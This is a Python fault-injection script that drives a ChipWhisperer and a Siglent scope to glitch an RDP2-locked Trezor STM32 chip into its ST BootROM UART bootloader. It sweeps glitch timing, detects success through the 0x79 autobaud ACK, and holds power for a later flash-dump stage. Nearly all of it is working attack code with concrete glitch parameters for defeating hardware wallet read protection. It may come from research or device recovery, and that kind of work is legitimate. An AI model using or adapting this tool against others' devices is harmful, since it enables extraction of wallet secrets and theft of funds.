#!/usr/bin/env python
"""glitch2_bootrom_entry.py - hunt the glitch that lands this RDP2 Trezor chip in
the ST BootROM *bootloader* (UART Read Memory lives there), DETECTED BY UART SYNC.

WHY THIS SCRIPT (2026-11-15 pivot): the FPB/SWD flash read needs GENUINE RDP1 and
hard-walls on our glitched chip (flash reads fault - see FINDINGS). The real
Trezor-RDP2 method (Kraken/Penthertz/mkesenheimer) reads flash via the BOOTLOADER's
Read Memory command, glitching the RDP check per 256B. The bootloader is reached BY
GLITCH, not by the BOOT pins - which is why the dead BOOT1/PB2 bond on these units
does not block it. So we stop detecting SWD-open and instead hunt for a glitch that
makes the BootROM run its bootloader: success = the UART autobaud answers 0x7F->0x79.

Reuses the PROVEN glitch core unchanged: 100 MHz clkgen, enable_only, lp-only
crowbar, VCAP-rise anchor on TIO3 (scope Trig-Out), por cold-boot frame, BOOT0=tio1
high. Only the DETECTOR changes (SWD RDP -> UART 0x79). On a hit it HOLDS power so
the bootloader session stays up for the Read-Memory stage-2.

Wiring unchanged: TIO1=BOOT0(high), TIO2=FTDI-TX tee on chip RX (left high_z = input
here; it's the comms line), TIO3=scope VCAP anchor, TIO4=NRST. FTDI=USART1, 115200 8E1.

Env: GB_EXT_MIN(17500) GB_EXT_MAX(20500) GB_STEP(5) GB_REPEAT_SET(11)
     GB_POWER_OFF_MS(200) GB_SETTLE_MS(30) GB_MAXSHOTS(200000) GB_LOOP(1)
     GB_ALSO_SWD(0: also probe SWD RDP each shot)
"""
import os, sys, time
import chipwhisperer as cw
import serial, vxi11
from serialfind import find_ftdi

def scope_arm_vcap():
    """Configure the Siglent to trigger on the VCAP rise (C1 rising 0.6V), NORM, so
    its rear Trig-Out pulses each cold boot -> CW TIO3 glitch trigger. The scope's
    NORM mode drifts, so we (re)assert this from the hunt loop periodically."""
    try:
        sc=vxi11.Instrument('10.11.13.220')
        try: sc.clear(); time.sleep(0.15)
        except Exception: pass
        sc.write('C1:VDIV 500MV'); sc.write('C1:CPL D1M'); sc.write('C1:OFST -0.75V')
        sc.write('C1:TRSL POS'); sc.write('TRSE EDGE,SR,C1,HT,OFF'); sc.write('C1:TRLV 0.6V')
        sc.write('TRMD NORM')
        return True
    except Exception as e:
        print('scope arm failed:', e); return False

EXT_MIN=int(os.environ.get('GB_EXT_MIN','17500')); EXT_MAX=int(os.environ.get('GB_EXT_MAX','20500'))
STEP=int(os.environ.get('GB_STEP','5'))
REPEATS=[int(x) for x in os.environ.get('GB_REPEAT_SET','11').split(',')]
POWER_OFF_MS=float(os.environ.get('GB_POWER_OFF_MS','200'))
SETTLE_MS=float(os.environ.get('GB_SETTLE_MS','30'))
MAXSHOTS=int(os.environ.get('GB_MAXSHOTS','200000'))
LOOP=os.environ.get('GB_LOOP','1')=='1'
ALSO_SWD=os.environ.get('GB_ALSO_SWD','0')=='1'
NRST='tio4'

def swd_rdp():
    try:
        import swd, gc
        d=swd.Swd(); r=(d.get_mem32(0x40023C14)>>8)&0xff
        try: del d
        except Exception: pass
        gc.collect(); return r
    except Exception:
        return None

def main():
    port=find_ftdi()
    ser=serial.Serial(port,115200,bytesize=8,parity='E',stopbits=1,timeout=0.12)
    print(f'[+] FTDI {port} 115200 8E1',flush=True)

    s=cw.scope(); s.clock.clkgen_freq=100e6
    for _ in range(30):
        if s.clock.adc_locked: break
        time.sleep(0.2)
    try:
        s.clock.adc_src='clkgen_x1'; s.clock.reset_adc(); time.sleep(0.3); s.adc.timeout=0.5
    except Exception: pass
    s.adc.samples=24400; s.adc.offset=0; s.adc.basic_mode='rising_edge'; s.adc.decimate=10
    g=s.glitch; g.clk_src='clkgen'; g.output='enable_only'; g.trigger_src='ext_single'
    g.width=40; g.offset=-45
    s.io.glitch_lp=True; s.io.glitch_hp=False
    s.trigger.triggers='tio3'; s.io.tio3='high_z'          # VCAP-rise anchor (scope Trig-Out)
    s.io.tio1=True                                          # BOOT0 HIGH
    s.io.tio2='high_z'                                      # FTDI-TX/chip-RX comms line (input)
    setattr(s.io,NRST,'high_z')
    s.io.target_pwr=True; time.sleep(0.3)
    scope_arm_vcap()
    print(f'[.] hunting BootROM-bootloader entry: ext {EXT_MIN}-{EXT_MAX} step {STEP}, '
          f'rep {REPEATS}, detect UART 0x79',flush=True)

    shots=0; any_bytes=0; best=None; nofire=0
    rep_i=0
    while shots<MAXSHOTS:
        rep=REPEATS[rep_i % len(REPEATS)]; rep_i+=1
        g.repeat=rep
        ext=EXT_MIN
        while ext<=EXT_MAX and shots<MAXSHOTS:
            shots+=1
            # por cold boot: NRST floats, power off, arm, power on -> VCAP rises -> glitch
            setattr(s.io,NRST,'high_z'); s.io.target_pwr=False; time.sleep(POWER_OFF_MS/1000.)
            g.ext_offset=ext; s.arm(); s.io.target_pwr=True
            try: fired=not s.capture()
            except Exception: fired=None
            # watchdog: a run of no-fires = scope trigger drifted -> re-assert it
            nofire = 0 if fired else nofire+1
            if nofire in (5,20) or shots%400==0:
                scope_arm_vcap()
            time.sleep(SETTLE_MS/1000.)
            # UART autobaud sync: 0x7F -> 0x79 (ACK) / 0x1F (NACK) ; try twice
            resp=b''
            for _ in range(3):
                ser.reset_input_buffer(); ser.write(b'\x7f'); ser.flush()
                resp=ser.read(4)
                if resp: break
            if resp: any_bytes+=1
            hit = (b'\x79' in resp)
            tag=''
            if resp: tag=f'UART<-{resp.hex()}'
            if hit:
                print(f'\n[***] BOOTLOADER ENTERED  shot#{shots} ext={ext} ({ext/100:.2f}us) rep={rep} '
                      f'-> 0x79 ACK  (UART {resp.hex()})',flush=True)
                # confirm with Get command (0x00 0xFF) -> ack + version/cmds
                ser.reset_input_buffer(); ser.write(b'\x00\xff'); ser.flush()
                g2=ser.read(20)
                print(f'      Get(0x00) -> {g2.hex() if g2 else "(no reply)"}',flush=True)
                rdp=swd_rdp()
                print(f'      SWD RDP=0x{rdp:02x}' if rdp is not None else '      SWD: closed',flush=True)
                print('[+] HOLDING power - bootloader session live. Run Read-Memory stage-2 now.',flush=True)
                try:
                    while True: time.sleep(1)
                except KeyboardInterrupt: pass
                return
            if shots%100==0 or (resp and resp!=b''):
                extra=''
                if ALSO_SWD and shots%100==0:
                    r=swd_rdp(); extra=f' swd_rdp={("0x%02x"%r) if r is not None else "closed"}'
                print(f'  [{time.strftime("%H:%M:%S")}] #{shots} ext={ext} ({ext/100:.2f}us) rep={rep} '
                      f'fired={fired} {tag}{extra}  (any-uart-bytes so far={any_bytes})',flush=True)
            ext+=STEP
        if not LOOP: break
    print(f'[!] no 0x79 in {shots} shots. any-uart-bytes={any_bytes} '
          + ('(got SOME bytes - bootloader may be entering; widen/adjust)'
             if any_bytes else '(ZERO uart bytes EVER - check FTDI RX<-chip TX wiring!)'),flush=True)

if __name__=='__main__':
    main()
